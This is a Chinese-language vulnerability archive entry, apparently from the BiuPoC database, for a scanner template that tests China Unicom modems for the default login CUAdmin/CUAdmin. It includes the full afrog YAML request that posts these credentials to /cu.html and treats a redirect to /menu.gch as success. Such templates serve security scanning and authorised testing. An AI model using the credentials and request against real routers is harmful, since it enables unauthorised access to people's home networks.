---
title: 'chinaunicom-modem-default-password: 中国联通 modem 默认密码'
cve: ''
severity: 高危
type: ''
vendor: ''
product: chinaunicom-modem
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/chinaunicom-modem-default-password.yaml
biupoc_url: https://poc.biu.life/ti/U-JK_gvLD_2GInQC8_U3YNcw-gnfNjfMwpa0mJ_ryHsSAb5ypvrLYGzdDlrss42fPuovCwKwOBymEcZRkUzT1uhLM264vQOPqWJttZYZKL44_l2kw49yeq21
references:
- https://blog.friskit.me/2020/05/31/bjunicom-network.html
- https://www.zhihu.com/question/643324548
- https://blog.csdn.net/weixin_42666760/article/details/140920073
- https://reese-0.github.io/Ta_da/tech/%E8%81%94%E9%80%9A%E8%B7%AF%E7%94%B1%E5%99%A8
- https://www.bilibili.com/video/BV1xz4y1379Z/
- https://router-network.com/china-unicom/china-unicom-192-168-1-1
- https://router-network.com/china-unicom-router-login
- https://github.com/8764zui/-China-Unicom-vn009
- https://www.ispreview.co.uk/talk/threads/china-unicom-vn007-review.38138/page-45
- https://192-168-0-1.com.cn/3125.html
---

# chinaunicom-modem-default-password: 中国联通 modem 默认密码

> 数据来源：[BiuPoC](https://poc.biu.life/ti/U-JK_gvLD_2GInQC8_U3YNcw-gnfNjfMwpa0mJ_ryHsSAb5ypvrLYGzdDlrss42fPuovCwKwOBymEcZRkUzT1uhLM264vQOPqWJttZYZKL44_l2kw49yeq21) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：chinaunicom-modem
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

中国联通 modem 默认密码

## PoC

```yaml
id: chinaunicom-modem-default-password

info:
  name: 中国联通 modem 默认密码
  author: daffainfo
  severity: high
  verified: false
  description: |-
    中国联通 modem 默认密码
  tags: chinaunicom,default-login
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /cu.html
      body: frashnum=&action=login&Frm_Logintoken=1&Username=CUAdmin&Password=CUAdmin&Username=&Password=
    expression: response.status == 302 && response.raw_header.bcontains(b"/menu.gch")
expression: r0()
```

独立文件：[`pocs/2025/2025_chinaunicom-modem-default-password-中国联通-modem-默认密码.yaml`](../../pocs/2025/2025_chinaunicom-modem-default-password-中国联通-modem-默认密码.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/chinaunicom-modem-default-password.yaml
- https://blog.friskit.me/2020/05/31/bjunicom-network.html
- https://www.zhihu.com/question/643324548
- https://blog.csdn.net/weixin_42666760/article/details/140920073
- https://reese-0.github.io/Ta_da/tech/%E8%81%94%E9%80%9A%E8%B7%AF%E7%94%B1%E5%99%A8
- https://www.bilibili.com/video/BV1xz4y1379Z/
- https://router-network.com/china-unicom/china-unicom-192-168-1-1
- https://router-network.com/china-unicom-router-login
- https://github.com/8764zui/-China-Unicom-vn009
- https://www.ispreview.co.uk/talk/threads/china-unicom-vn007-review.38138/page-45
- https://192-168-0-1.com.cn/3125.html
